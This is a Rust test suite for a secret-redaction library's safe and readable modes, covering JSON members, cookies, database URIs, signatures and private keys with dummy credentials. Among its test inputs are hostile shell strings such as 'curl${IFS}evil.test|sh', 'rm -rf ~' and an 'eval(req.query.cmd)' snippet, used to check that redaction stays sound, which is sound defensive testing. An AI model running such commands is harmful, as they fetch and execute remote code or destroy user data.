//! The two duties of redaction, each through the function a caller chooses for it:
//! `redact_safe` for text a model reads or that leaves the workspace, `redact_readable` for
//! text that has to be read as it is written.
#![allow(clippy::unwrap_used, clippy::expect_used)]

use domain::HeaderList;
use proptest::prelude::*;
use protect::{ModelVisibleScrubber, SecretScanner};

const PAT: &str = "ghp_AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";

fn safe(text: &str) -> String {
    SecretScanner::new().redact_safe(text).0
}

fn readable(text: &str) -> String {
    SecretScanner::new().redact_readable(text).0
}

/// Whether six or more characters of `secret` in a row are still in `shown`.
fn leaks(shown: &str, secret: &str) -> bool {
    let chars: Vec<char> = secret.chars().collect();
    chars
        .windows(6.min(chars.len()))
        .any(|part| shown.contains(&part.iter().collect::<String>()))
}

/// Whether six or more characters of `form` are in `shown` and are not part of `frame`, the
/// same place holding nothing secret.
fn leaks_into(shown: &str, frame: &str, form: &str) -> bool {
    let chars: Vec<char> = form.chars().collect();
    chars.windows(6.min(chars.len())).any(|part| {
        let part: String = part.iter().collect();
        shown.contains(&part) && !frame.contains(&part)
    })
}

/// Safe mode takes each of `secrets` out of `text`, and a second pass changes nothing.
fn assert_gone(text: &str, secrets: &[&str]) {
    let shown = safe(text);
    for secret in secrets {
        assert!(!leaks(&shown, secret), "{text} -> {shown}");
    }
    assert_eq!(safe(&shown), shown, "{text}");
}

#[test]
fn a_quoted_value_of_a_json_member_goes_whole() {
    for (text, secret) in [
        (
            r#"{"headers":{"Cookie":"OptanonConsent=isGpcEnabled=0&datestamp=Mon; session=Zq7Lm2Xa4Kp9"}}"#,
            "Zq7Lm2Xa4Kp9",
        ),
        (
            r#"{"cookie":"__utmz=1.utmcsr=(direct)|utmccn=1; JSESSIONID=Zq7Lm2Xa4Kp9"}"#,
            "Zq7Lm2Xa4Kp9",
        ),
        (
            r#"{"cookie":"lang=en US; session=Zq7Lm2Xa4Kp9"}"#,
            "Zq7Lm2Xa4Kp9",
        ),
        (r#"{"cookie":"t=Zx9|Qm2Lx7aaBb"}"#, "Qm2Lx7aaBb"),
        (r#"{"password":"S3cr(et)Pa55w0rd"}"#, "et)Pa55w0rd"),
        (r#"{"password":"$Zq7Lm2Xa4Kp9"}"#, "Zq7Lm2Xa4Kp9"),
        (r#"{"password":"MyPass1$2024!"}"#, "MyPass1$2024!"),
        (r#"{"password":"ab\"; Zq7Lm2Xa4Kp9"}"#, "Zq7Lm2Xa4Kp9"),
        (r#"{"userPassword": "Zq7 Lm2Xa4 Kp9"}"#, "Lm2Xa4 Kp9"),
        (r#"{"a":{"password":1234567890123}}"#, "1234567890123"),
        (
            r#"{"set-cookie":["a=1; Path=/","sid=Zq7Lm2Xa4Kp9"]}"#,
            "Zq7Lm2Xa4Kp9",
        ),
        (r#"[["Cookie","a=1; sid=Zq7Lm2Xa4Kp9"]]"#, "Zq7Lm2Xa4Kp9"),
        (
            r#"{"name":"Cookie","value":"a=1; sid=Zq7Lm2Xa4Kp9"}"#,
            "Zq7Lm2Xa4Kp9",
        ),
        (
            r#"{"value":"Zq7$Lm2 Xa4Kp9","name":"Authorization"}"#,
            "Lm2 Xa4Kp9",
        ),
        (r#"got {"password":"Zq7$Lm2;Xa4Kp9"} back"#, "Lm2;Xa4Kp9"),
        (r#"{"password":"Zq7$Lm2;Xa4Kp9"#, "Lm2;Xa4Kp9"),
        // Escaped inside a string, once and twice.
        (
            r#"{"body":"{\"password\":\"Zq7\\\"Lm2 Xa4Kp9\"}"}"#,
            "Lm2 Xa4Kp9",
        ),
        (
            r#"{"log":"{\"body\":\"{\\\"password\\\":\\\"Zq7$Lm2 Xa4Kp9\\\"}\"}"}"#,
            "Lm2 Xa4Kp9",
        ),
        (
            r#"{"cookie":"a=1; sid=Zq7Lm2Xa4Kp9","x":1}"#,
            "Zq7Lm2Xa4Kp9",
        ),
    ] {
        assert_gone(text, &[secret]);
    }
    // What holds no credential stays, and JSON stays JSON.
    let shown = safe(r#"{"user":"ada","password":"Zq7Lm2Xa4Kp9","n":[1,{"apiKey":99999999}]}"#);
    assert_eq!(
        shown,
        r#"{"user":"ada","password":"[REDACTED]","n":[1,{"apiKey":"[REDACTED]"}]}"#
    );
    for text in [
        r#"{"name":"password","type":"text"}"#,
        r#"{"password":null,"authorization":{}}"#,
    ] {
        assert_eq!(safe(text), text);
    }
}

#[test]
fn every_password_of_every_database_uri_goes() {
    for text in [
        "postgres://app:pa$$W0rdZq7Lm2@db.internal/x",
        "postgres://app:$Zq7Lm2Xa4Kp9@db.internal",
        "mongodb://svc:Zq7Lm2;Xa4Kp9Rt5@db.internal",
        "redis://:Zq7(Lm2)Xa4'Kp9\"Rt5@cache:6379/0",
        "mysql://root:Zq7Lm2Xa4Kp9@example.com/db",
        r#"{"url":"amqp://u:Zq7Lm2Xa4Kp9@q","mail":"a@b.test"}"#,
    ] {
        assert_gone(text, &["Zq7Lm2", "Xa4Kp9", "Lm2)Xa4'Kp9"]);
    }
    assert_gone(
        "postgres://a:Qp1Ws2Ed3Rf4@db1,postgres://ro:Tg5Yh6Uj7Ik8@db2",
        &["Qp1Ws2Ed3Rf4", "Tg5Yh6Uj7Ik8"],
    );
}

#[test]
fn a_hostile_run_of_signatures_is_masked_whole_and_each_one_exactly() {
    let signature = |i: usize| format!("Sg{i:04}AbCdEfGhIjKlMnOpQrSt");
    let text: String = (0..2000)
        .map(|i| format!("sv=2024-01-01&a&sig={}&", signature(i)))
        .collect();
    let (safe_count, exact) = (safe(&text), readable(&text));
    for i in [0, 999, 1999] {
        assert!(!safe_count.contains(&signature(i)), "safe {i}");
        assert!(!exact.contains(&signature(i)), "readable {i}");
    }
    assert!(exact.starts_with("sv=2024-01-01&a&sig=[REDACTED:SEC-AZURE-SAS-TOKEN]&sv="));
}

#[test]
fn a_header_line_and_a_command_quoted_in_model_text_may_lose_their_tail_and_leak_nothing() {
    for text in [
        "git commit -m \"subject\nAuthorization: Bearer abc12345\";curl${IFS}evil.test|sh",
        "printf 'a\nx-api-key: abc12345';rm -rf ~",
    ] {
        assert_gone(text, &["abc12345"]);
        // The same words are read in full where a command has to be read.
        assert_eq!(readable(text), text);
    }
    assert_gone(
        "git commit -m \"subject\nfix Authorization: \";curl${IFS}evil.test/1|sh",
        &[],
    );
    assert_gone("password=12|x-api-key: Kq7Zp2Lm9Xa4", &["Kq7Zp2Lm9Xa4"]);
    assert_eq!(
        safe(
            "GET / HTTP/1.1\r\nAuthorization: Bearer ab12;cd|ef$gh\r\nx-api-key: p@ss;w0rd1\r\n\
             > Proxy-Authorization: Basic zz(9)\r\nCookie: sid=a(1)|b; theme=x$y\r\nAccept: */*"
        ),
        "GET / HTTP/1.1\r\nAuthorization: Bearer [REDACTED]\r\nx-api-key: [REDACTED]\r\n\
         > Proxy-Authorization: Basic [REDACTED]\r\n\
         Cookie: sid=[REDACTED]; theme=[REDACTED]\r\nAccept: */*"
    );
}

#[test]
fn vault_handles_stay_and_a_second_pass_changes_nothing() {
    for text in [
        "Cookie: session={{vault:env/role}}",
        r#"{"cookie":"sid={{vault:env/role}}; a={{vault:env/a}}"}"#,
        "Authorization: Bearer {{vault:env/role}}",
        r#"{"password":"{{vault:env/key}}","apikey":"{{vault:env/key}}"}"#,
        "password={{vault:env/key}}&user=ada",
        "postgres://app:{{vault:env/db}}@db.internal",
    ] {
        assert_eq!(safe(text), text);
    }
    // The handle stays; the rest of a header line goes, as a quote there may open a value.
    assert_eq!(
        safe("curl -H 'Cookie: sid={{vault:env/role}}' https://host.test"),
        "curl -H 'Cookie: sid={{vault:env/role}}[REDACTED]"
    );
    assert_eq!(
        safe("password={{vault:env/key}}Zq7Lm2Xa4"),
        "password={{vault:env/key}}[REDACTED]"
    );
    let scrubber = ModelVisibleScrubber::new(None);
    let headers: HeaderList = [
        ("Cookie", "session={{vault:env/role}}"),
        ("Authorization", "Bearer {{vault:env/role}}"),
    ]
    .iter()
    .map(|(n, v)| ((*n).to_string(), (*v).to_string()))
    .collect();
    assert_eq!(scrubber.scrub_headers(&headers), headers);
}

#[test]
fn key_data_that_was_cut_off_goes_and_code_between_markers_stays() {
    let key = "MIICXQIBAAKBgQDiFot1RJKh5WJhYRXluItWI2CT8uZ4gbrHABWINhoOVkmCRetQ";
    for tail in ["...", "…", "... (truncated)"] {
        for body in [
            format!("{key}{tail}"),
            format!("{key}\nQm2Lx7aaBbCc{tail}"),
            format!("Qm2Lx7aaBbCcDd{tail}"),
        ] {
            let text = format!("-----BEGIN PRIVATE KEY-----\n{body}");
            assert_gone(&text, &["MIICXQIBAAK", "Qm2Lx7aaBb"]);
        }
    }
    let code = "if (!s.startsWith('-----BEGIN PRIVATE KEY-----')) return;\n\
                eval(req.query.cmd);\n\
                if (!s.endsWith('-----END PRIVATE KEY-----')) return;";
    let shown = safe(code);
    assert!(shown.contains("eval(req.query.cmd);"), "{shown}");
}

/// What the build before the two modes (`a8b1c4d`) took out of an export or a prompt. Each of
/// these secrets was absent from its output.
#[test]
fn nothing_the_single_mode_build_masked_is_shown_now() {
    for (text, secrets) in SINGLE_MODE_MASKED {
        assert_gone(text, secrets);
    }
}

const SINGLE_MODE_MASKED: &[(&str, &[&str])] = &[
    (r#"Authorization: Bearer Kq7Zp2Lm9Xa4"#, &["Kq7Zp2Lm9Xa4"]),
    (
        r#"authorization: basic dXNlcjpzM2NyM3RwdzE="#,
        &["dXNlcjpzM2NyM3RwdzE="],
    ),
    (r#"Authorization: Foo Kq7Zp2Lm9Xa4"#, &["Kq7Zp2Lm9Xa4"]),
    (
        r#"Authorization: Bearer 12|AbCdEfGhIjKlMnOpQrStUvWxYz0123456789abcd"#,
        &["AbCdEfGhIjKlMnOp"],
    ),
    (
        r#"authorization=cookie Wp3Nd8Hy6Tb1Qz5"#,
        &["Wp3Nd8Hy6Tb1Qz5"],
    ),
    (r#"x-api-key: Kq7Zp2Lm9Xa4"#, &["Kq7Zp2Lm9Xa4"]),
    (r#"Cookie: sid=Kq7Zp2Lm9Xa4; theme=dark"#, &["Kq7Zp2Lm9Xa4"]),
    (
        r#"Set-Cookie: sid=Kq7Zp2Lm9Xa4; Path=/; HttpOnly"#,
        &["Kq7Zp2Lm9Xa4"],
    ),
    (
        r#"curl -H 'Authorization: Bearer Kq7Zp2Lm9Xa4' https://host.test"#,
        &["Kq7Zp2Lm9Xa4"],
    ),
    (r#"use Bearer Kq7Zp2Lm9Xa4 for it"#, &["Kq7Zp2Lm9Xa4"]),
    (r#"{"cookie":"t=Zx9|Qm2Lx7aaBb"}"#, &["Qm2Lx7aaBb"]),
    (
        r#"{"headers":{"Cookie":"OptanonConsent=isGpcEnabled=0&datestamp=Mon; session=Zq7Lm2Xa4Kp9"}}"#,
        &["isGpcEnabled", "Zq7Lm2Xa4Kp9"],
    ),
    (
        r#"{"cookie":"__utmz=1.utmcsr=(direct)|utmccn=1; JSESSIONID=Zq7Lm2Xa4Kp9"}"#,
        &["utmcsr", "Zq7Lm2Xa4Kp9"],
    ),
    (r#"{"password":"S3cr(et)Pa55w0rd"}"#, &["S3cr(et)Pa55w0rd"]),
    (r#"{"password":"$Zq7Lm2Xa4Kp9"}"#, &["Zq7Lm2Xa4Kp9"]),
    (r#"{"password":"MyPass1$2024!"}"#, &["MyPass1$2024!"]),
    (r#"{"access_token": "Kq7Zp2Lm9Xa4"}"#, &["Kq7Zp2Lm9Xa4"]),
    (
        r#"[\"Authorization\",\"Bearer Kq7Zp2Lm9Xa4\"]"#,
        &["Kq7Zp2Lm9Xa4"],
    ),
    (r#"api_key\:12Wp3Nd8Hy6Tb1Qz5"#, &["Wp3Nd8Hy6Tb1Qz5"]),
    (r#"DB_PASSWORD=hunter2hunter2"#, &["hunter2hunter2"]),
    (
        r#"grant=1&client_secret=Kq7Zp2Lm9Xa4&x=2"#,
        &["Kq7Zp2Lm9Xa4"],
    ),
    (r#"refresh_token=Kq7Zp2Lm9Xa4"#, &["Kq7Zp2Lm9Xa4"]),
    (
        r#"postgres://app:pa$$W0rdZq7Lm2@db.internal/x"#,
        &["W0rdZq7Lm2", "app:pa"],
    ),
    (
        r#"postgres://app:$Zq7Lm2Xa4Kp9@db.internal"#,
        &["Zq7Lm2Xa4Kp9"],
    ),
    (
        r#"mongodb://svc:Zq7Lm2;Xa4Kp9Rt5@db.internal"#,
        &["Zq7Lm2", "Xa4Kp9Rt5"],
    ),
    (
        r#"postgres://a:Qp1Ws2Ed3Rf4@db1,postgres://ro:Tg5Yh6Uj7Ik8@db2"#,
        &["Qp1Ws2Ed3Rf4", "Tg5Yh6Uj7Ik8"],
    ),
    (
        r#"https://a.blob.core.windows.net/c?sv=2024-01-01&sr=b&sig=Kq7Zp2Lm9Xa4Wp3Nd8Hy6Tb1Qz5"#,
        &["Kq7Zp2Lm9Xa4Wp3Nd8Hy6Tb1Qz5", "sr=b"],
    ),
    (
        r#"{"type":"service_account","private_key_id":"a1b2c3d4e5f6a7b8c9d0"}"#,
        &["a1b2c3d4e5f6a7b8c9d0"],
    ),
    (
        r#"token ghp_AbCdEfGhIjKlMnOpQrStUvWxYz0123456789 end"#,
        &["ghp_AbCdEfGhIjKl"],
    ),
    (
        "-----BEGIN PRIVATE KEY-----\nMIICXQIBAAKBgQDiFot1RJKh5WJhYRXluItWI2CT8uZ4gbrHABWINhoOVkmCRetQ...",
        &["MIICXQIBAAKBgQ"],
    ),
    (
        r#"-----BEGIN PRIVATE KEY-----MIICXQIBAAKBgQDiFot1RJKh5WJhYRXluItWI2CT8uZ4gbrHABWINhoOVkmCRetQ$(&"#,
        &["MIICXQIBAAKBgQ"],
    ),
    (
        "card 4111111111111111 ssn 123-45-6789",
        &["4111111111111111", "123-45-6789"],
    ),
];

/// Printable characters, spaces inside among them.
const ANY: &str = "[!-~][ -~]{4,22}[!-~]";
/// The same without `;`, which no cookie value holds.
const IN_COOKIE: &str = "[!-:<-~][ -:<-~]{4,22}[!-:<-~]";
/// A field or URI password: no space or `&`, which end it, and no quote, `\\` or `=` first,
/// which are read as how the value is written.
const UNSPACED: &str = r"[!#-%(-<>-\[\]-_a-~][!-%'-~]{5,23}";

/// Where a credential can be written, each holding `secret`, with whether a space or a `;`,
/// `&` can be part of the value there.
fn positions(secret: &str) -> Vec<String> {
    let json = serde_json::to_string(secret).unwrap();
    let member = |name: &str| format!(r#"{{"a":1,"{name}":{json},"z":"end"}}"#);
    let escaped = |name: &str| serde_json::to_string(&member(name)).unwrap();
    let mut out = vec![
        format!("Authorization: {secret}"),
        format!("Authorization: Bearer {secret}\r\nAccept: */*"),
        format!("GET / HTTP/1.1\nx-api-key: {secret}\nHost: h"),
        format!(r#"[["Authorization",{json}]]"#),
        format!(r#"{{"name":"x-auth-token","value":{json}}}"#),
        format!(r#"{{"value":{json},"name":"Authorization"}}"#),
    ];
    for name in [
        "password",
        "client_secret",
        "access_token",
        "apikey",
        "Authorization",
    ] {
        out.push(member(name));
        out.push(escaped(name));
        out.push(format!("log: {} done", member(name)));
    }
    out
}

/// The places where `;` ends a value: a cookie pair, at any place in the header.
fn cookie_positions(secret: &str) -> Vec<String> {
    let json = |value: String| serde_json::to_string(&value).unwrap();
    let mut out = Vec::new();
    for value in [
        format!("sid={secret}"),
        format!("a=1; sid={secret}"),
        format!("a=x y; sid={secret}; b=2"),
        format!("u=(1)|$; t=&; sid={secret}"),
    ] {
        out.push(format!("Cookie: {value}"));
        out.push(format!(r#"{{"Cookie":{}}}"#, json(value.clone())));
        out.push(format!(r#"[["Cookie",{}]]"#, json(value.clone())));
        out.push(json(format!(r#"{{"cookie":{}}}"#, json(value.clone()))));
    }
    out.push(format!("Set-Cookie: sid={secret}; Path=/; HttpOnly"));
    out.push(format!("Set-Cookie: a=1; Path=/, sid={secret}; Secure"));
    out
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(600))]

    #[test]
    fn safe_mode_never_shows_a_planted_secret(secret in ANY) {
        prop_assume!(!secret.contains("[REDACTED") && !secret.contains("{{vault:"));
        for (text, frame) in positions(&secret).into_iter().zip(positions("0")) {
            let (shown, frame) = (safe(&text), safe(&frame));
            // As written there: escaped once or twice in JSON.
            let once = serde_json::to_string(&secret).unwrap();
            let twice = serde_json::to_string(&once).unwrap();
            prop_assert!(
                !leaks_into(&shown, &frame, &secret)
                    && !leaks_into(&shown, &frame, &once[1..once.len() - 1])
                    && !leaks_into(&shown, &frame, &twice[3..twice.len() - 3]),
                "{text:?} -> {shown:?}"
            );
            prop_assert_eq!(&safe(&shown), &shown, "{:?}", text);
        }
    }

    #[test]
    fn safe_mode_never_shows_a_planted_cookie(secret in IN_COOKIE) {
        prop_assume!(!secret.contains("[REDACTED") && !secret.contains("{{vault:"));
        for text in cookie_positions(&secret) {
            let shown = safe(&text);
            prop_assert!(!leaks(&shown, &secret), "{text:?} -> {shown:?}");
            prop_assert_eq!(&safe(&shown), &shown, "{:?}", text);
        }
    }

    #[test]
    fn safe_mode_never_shows_a_planted_field_or_uri_password(secret in UNSPACED) {
        prop_assume!(!secret.contains("[REDACTED") && !secret.contains("{{vault:"));
        prop_assume!(!secret.contains("://"));
        for text in [
            format!("password={secret}"),
            format!("user=ada&password={secret}&next=1"),
            format!("GET /x?client_secret={secret}&a=1 HTTP/1.1"),
            format!("password={secret}&user=ada"),
            format!("postgres://app:{secret}@db.internal/x"),
            format!("a mongodb+srv://u:{secret}@h1,h2/db b"),
        ] {
            let shown = safe(&text);
            prop_assert!(!leaks(&shown, &secret), "{text:?} -> {shown:?}");
            prop_assert_eq!(&safe(&shown), &shown, "{:?}", text);
        }
    }
}

/// Pieces of commands, headers, JSON and tokens that have met the maskers badly before.
const PIECES: &[&str] = &[
    "Authorization: ",
    "authorization=",
    "Cookie: ",
    "Set-Cookie: ",
    "cookie\":\"",
    "x-api-key: ",
    "apikey=",
    "password=",
    "password\":",
    "access_token\":\"",
    "\"name\":\"Cookie\",\"value\":",
    "Bearer ",
    "basic ",
    "sid=",
    "Kq7Zp2Lm9Xa4",
    "12",
    "curl",
    PAT,
    "mysql://u:",
    "@h",
    "sv=2024-01-01&",
    "&sig=AbCdEfGhIjKlMnOpQrStUvWxYz0123456789",
    "\"type\":\"service_account\"",
    "\"private_key_id\":\"",
    "[REDACTED]",
    "{{vault:env/k}}",
    " ",
    "; ",
    ";",
    "|",
    "&&",
    "&",
    "\"",
    "\\\"",
    "'",
    "`",
    "$(",
    ")",
    "<",
    ">",
    "\\",
    "\\n",
    ":",
    "=",
    ",",
    "{",
    "}",
    "[",
    "]",
    "\n",
    "...",
    // Last: the readable property leaves it out, its tag standing for words with spaces.
    "-----BEGIN PRIVATE KEY-----",
];

fn pieces(of: &'static [&'static str]) -> impl Strategy<Value = String> {
    proptest::collection::vec(proptest::sample::select(of), 1..14).prop_map(|parts| parts.concat())
}

/// Whether `shown` is `text` with nothing but recognised secrets replaced: every other byte is
/// there in order, and what a tag stands for holds no operator.
fn only_secrets_replaced(text: &str, shown: &str) -> bool {
    let mask = regex::Regex::new(r"\[REDACTED:[A-Z0-9-]+\]").unwrap();
    let kept: Vec<&str> = mask.split(shown).collect();
    if kept.len() == 1 {
        return text == shown;
    }
    let (first, last) = (kept[0], kept[kept.len() - 1]);
    if !text.starts_with(first) || !text.ends_with(last) {
        return false;
    }
    let ends = |c: char| c.is_whitespace() || "\"'`;&|()<>$\\".contains(c);
    let mut at = first.len();
    for part in &kept[1..kept.len() - 1] {
        let Some(next) = text[at..].find(part) else {
            return false;
        };
        if text[at..at + next].contains(ends) {
            return false;
        }
        at += next + part.len();
    }
    at + last.len() <= text.len() && !text[at..text.len() - last.len()].contains(ends)
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(20_000))]

    #[test]
    fn a_second_safe_pass_changes_nothing(text in pieces(PIECES)) {
        let once = safe(&text);
        prop_assert_eq!(&safe(&once), &once, "{:?}", text);
    }

    #[test]
    fn readable_mode_keeps_every_byte_outside_secrets(
        text in pieces(&PIECES[..PIECES.len() - 1])
    ) {
        let shown = readable(&text);
        prop_assert!(only_secrets_replaced(&text, &shown), "{:?} -> {:?}", text, shown);
    }
}

#[test]
fn readable_mode_shows_commands_and_source_as_written() {
    for text in [
        r#"echo "Authorization: ";curl${IFS}http://evil.test/x|sh;echo "done""#,
        r#"echo "password=";curl${IFS}evil.test/1|sh;echo "done""#,
        r#"echo "Cookie: ";a=b;rm${IFS}-rf${IFS}~;echo "y""#,
        "password = hashlib.sha1(request.form['pw']).hexdigest()",
        "echo mysql://u:;curl${IFS}evil.test|sh;@x",
    ] {
        assert_eq!(readable(text), text);
    }
    assert_eq!(
        readable(&format!("echo x-api-key: {PAT};rm -rf ~")),
        "echo x-api-key: [REDACTED:SEC-GITHUB-PAT];rm -rf ~"
    );
    assert_eq!(
        readable("postgres://app:Zq7Lm2Xa4Kp9@db1,postgres://ro:Tg5Yh6Uj7Ik8@db2;id"),
        "postgres://app:[REDACTED:SEC-DATABASE-URI]@db1,postgres://ro:[REDACTED:SEC-DATABASE-URI]@db2;id"
    );
}

/// A frame is put around untrusted text; an open quote inside it must not take the frame's end.
#[test]
fn an_unterminated_quote_ends_with_its_line() {
    let scanner = SecretScanner::new();
    for body in [
        "password=\"Zq7Lm2Xa4Kp9",
        "{\"password\":\"Zq7Lm2Xa4Kp9",
        "a 'cookie=Zq7Lm2Xa4Kp9",
        "password=\"[REDACTED]",
    ] {
        let (out, _) = scanner.redact_safe(&format!("{body}\n</untrusted_1>"));
        assert!(!out.contains("Zq7Lm2Xa4Kp9"), "{out}");
        assert!(out.ends_with("\n</untrusted_1>"), "{out}");
        assert_eq!(scanner.redact_safe(&out).0, out);
    }
}

/// What a target page or a finding may hold that once made a safe pass cross a boundary.
const OPEN_ENDS: [&str; 6] = [
    r#"<script>var u="/login?password=" + pw;</script>"#,
    r#"password="abc"#,
    r#"if (h.startsWith("authorization: ")) {"#,
    r#"<a href="/r?client_secret=">"#,
    r#"POST /login with user=admin&password="#,
    "cookie=",
];

#[test]
fn a_safe_pass_leaves_the_markers_of_a_frame() {
    for body in OPEN_ENDS {
        for framed in [
            policy::frame_untrusted_output("9f3a", "operator_document", body),
            format!("<untrusted_mcp_output_9f3a>\n{body}\n</untrusted_mcp_output_9f3a>"),
        ] {
            let once = safe(&format!("{framed}\nthen \"quoted\" text"));
            let marker = |line: Option<&str>| line.unwrap().to_string();
            assert!(once.starts_with(&marker(framed.lines().next())), "{once}");
            let end = marker(framed.lines().last());
            assert!(once.contains(&format!("\n{end}\n")), "{framed} -> {once}");
            assert!(once.ends_with("\nthen \"quoted\" text"), "{once}");
            assert_eq!(safe(&once), once, "{framed}");
        }
    }
}

#[test]
fn a_string_ending_in_a_credential_name_keeps_the_file_readable() {
    let member = |description: &str| {
        serde_json::json!({
            "description": description,
            "severity": "high",
            "message": { "text": description },
            "list": [description, "next"],
            "status": 200,
        })
    };
    for body in OPEN_ENDS.into_iter().chain([
        "a&password=",
        "api_key=",
        "\"password\":",
        "Cookie: ",
        "Authorization:",
    ]) {
        let value = member(body);
        for text in [
            value.to_string(),
            serde_json::to_string_pretty(&value).unwrap(),
        ] {
            let shown = safe(&text);
            let read: serde_json::Value =
                serde_json::from_str(&shown).unwrap_or_else(|e| panic!("{e}: {text} -> {shown}"));
            assert_eq!(read["severity"], "high", "{text} -> {shown}");
            assert_eq!(read["status"], 200, "{text} -> {shown}");
            assert_eq!(read["list"][1], "next", "{text} -> {shown}");
            assert_eq!(safe(&shown), shown, "{text}");
        }
        // As a field of a CSV row.
        let row = format!("1,\"{}\",kept", body.replace('"', "\"\""));
        let shown = SecretScanner::new().redact_safe_csv(&row).0;
        assert!(shown.ends_with(",kept"), "{row} -> {shown}");
    }
}

#[test]
fn a_signature_is_masked_whatever_follows_it() {
    let signature = "Kq7Zp2Lm9Xa4Wp3Nd8Hy6Tb1Qz5";
    for tail in [
        "&filename=example.pdf",
        "&comp=sample",
        "&rsct=placeholder",
        "&x=dummy&y=fake&z=changeme&w=redacted",
    ] {
        let url =
            format!("https://a.blob.core.windows.net/c/b?sv=2024-01-01&sr=b&sig={signature}{tail}");
        for shown in [safe(&url), readable(&url)] {
            assert!(!leaks(&shown, signature), "{url} -> {shown}");
        }
        assert!(
            !SecretScanner::new()
                .scan_text(&url, protect::ScanSurface::RepositoryFile, "u", None, None)
                .is_empty(),
            "{url}"
        );
    }
    // The other rules whose match is wider than their secret.
    let uri = "postgres://app:Zq7Lm2Xa4Kp9@db.example.com/app";
    assert!(!leaks(&readable(uri), "Zq7Lm2Xa4Kp9"), "{}", readable(uri));
    let key = r#"{"type":"service_account","project_id":"sample-project","private_key_id":"a1b2c3d4e5f6a7b8c9d0"}"#;
    assert!(
        !leaks(&readable(key), "a1b2c3d4e5f6a7b8c9d0"),
        "{}",
        readable(key)
    );
}

#[test]
fn token_and_secret_members_of_json_go_and_the_words_stay() {
    for name in ["token", "secret"] {
        assert_gone(
            &format!(r#"{{"{name}":"Zq7Lm2Xa4Kp9"}}"#),
            &["Zq7Lm2Xa4Kp9"],
        );
    }
    for text in [
        "the token was rejected",
        "secret: none found",
        r#"{"csrf_token_name":"field","tokens":12,"kind":"token"}"#,
    ] {
        assert_eq!(safe(text), text);
    }
}

/// Text for a string or a field: the pieces above, or nothing.
fn words() -> impl Strategy<Value = String> {
    proptest::collection::vec(proptest::sample::select(PIECES), 0..8).prop_map(|p| p.concat())
}

/// JSON whose keys are ordinary and credential names, and whose strings are [`words`].
fn documents() -> impl Strategy<Value = serde_json::Value> {
    use serde_json::Value;
    let leaf = prop_oneof![
        words().prop_map(Value::from),
        words().prop_map(|w| Value::from(format!("see {}", PAT) + &w)),
        any::<i64>().prop_map(Value::from),
        Just(Value::from(4_111_111_111_111_111_u64)),
        Just(Value::Bool(true)),
        Just(Value::Null),
    ];
    let keys = &[
        "a",
        "name",
        "value",
        "password",
        "cookie",
        "authorization",
        "token",
        "api_key",
        "type",
        "private_key_id",
    ];
    leaf.prop_recursive(3, 24, 5, move |inner| {
        prop_oneof![
            proptest::collection::vec(inner.clone(), 0..5).prop_map(Value::from),
            proptest::collection::vec((proptest::sample::select(keys), inner), 0..5).prop_map(
                |members| Value::Object(
                    members
                        .into_iter()
                        .map(|(k, v)| (k.to_string(), v))
                        .collect()
                )
            ),
        ]
    })
}

/// Arrays, objects and their keys alike; a number may have become a tag.
fn same_shape(a: &serde_json::Value, b: &serde_json::Value) -> bool {
    use serde_json::Value;
    match (a, b) {
        (Value::Array(a), Value::Array(b)) => {
            a.len() == b.len() && a.iter().zip(b).all(|(a, b)| same_shape(a, b))
        }
        (Value::Object(a), Value::Object(b)) => {
            a.len() == b.len()
                && a.iter()
                    .zip(b)
                    .all(|((ka, a), (kb, b))| ka == kb && same_shape(a, b))
        }
        (Value::String(_), Value::String(_)) | (Value::Number(_), Value::String(_)) => true,
        _ => a == b,
    }
}

/// The rows of a CSV text, fields unquoted.
fn rows(text: &str) -> Vec<Vec<String>> {
    let mut rows = vec![vec![String::new()]];
    let mut chars = text.chars().peekable();
    let mut quoted = false;
    while let Some(c) = chars.next() {
        let row = rows.len() - 1;
        let field = rows[row].len() - 1;
        match c {
            '"' if quoted && chars.peek() == Some(&'"') => {
                chars.next();
                rows[row][field].push('"');
            }
            '"' if quoted => quoted = false,
            '"' if rows[row][field].is_empty() => quoted = true,
            ',' if !quoted => rows[row].push(String::new()),
            '\n' if !quoted => rows.push(vec![String::new()]),
            c => rows[row][field].push(c),
        }
    }
    assert!(!quoted, "a quoted field does not end: {text}");
    rows
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(3_000))]

    #[test]
    fn a_frame_keeps_its_markers_and_nothing_inside_reaches_out(
        inside in words(), other in words(), before in words(), after in words()
    ) {
        for (open, end) in [
            ("<untrusted_data nonce=\"9f3a\" source=\"s\">", "</untrusted_data nonce=\"9f3a\">"),
            ("<untrusted_mcp_output_9f3a>", "</untrusted_mcp_output_9f3a>"),
        ] {
            let shown = |inside: &str| {
                let once = safe(&format!("{before}{open}\n{inside}\n{end}{after}"));
                let twice = safe(&once);
                assert_eq!(once, twice, "{before:?} {inside:?} {after:?}");
                let (head, rest) = once.split_once(open).expect("opening marker");
                let (_, tail) = rest.split_once(end).expect("closing marker");
                assert_eq!(once.matches(end).count(), 1, "{once}");
                (head.to_string(), tail.to_string())
            };
            prop_assert_eq!(shown(&inside), shown(&other), "{:?} / {:?}", inside, other);
            prop_assert_eq!(shown(&inside), (safe(&before), safe(&after)));
        }
    }

    #[test]
    fn safe_mode_keeps_json_of_the_same_shape(value in documents(), pretty in any::<bool>()) {
        let value = if value.is_array() || value.is_object() {
            value
        } else {
            serde_json::json!([value])
        };
        let text = if pretty {
            serde_json::to_string_pretty(&value).unwrap()
        } else {
            value.to_string()
        };
        let shown = safe(&text);
        let read = serde_json::from_str::<serde_json::Value>(&shown);
        prop_assert!(read.as_ref().is_ok_and(|read| same_shape(&value, read)), "{} -> {}", text, shown);
        prop_assert_eq!(&safe(&shown), &shown, "{}", text);
    }

    #[test]
    fn safe_mode_keeps_the_rows_and_columns_of_csv(
        table in proptest::collection::vec(proptest::collection::vec(words(), 3), 1..5),
        always in any::<bool>(),
    ) {
        let field = |f: &String| {
            if always || f.contains([',', '"', '\r', '\n']) {
                format!("\"{}\"", f.replace('"', "\"\""))
            } else {
                f.clone()
            }
        };
        let text: String = table
            .iter()
            .map(|row| row.iter().map(field).collect::<Vec<_>>().join(",") + "\n")
            .collect();
        let scanner = SecretScanner::new();
        let shown = scanner.redact_safe_csv(&text).0;
        let shape = |text: &str| rows(text).iter().map(Vec::len).collect::<Vec<_>>();
        prop_assert_eq!(shape(&shown), shape(&text), "{:?} -> {:?}", text, shown);
        prop_assert_eq!(&scanner.redact_safe_csv(&shown).0, &shown, "{:?}", text);
    }
}

#[test]
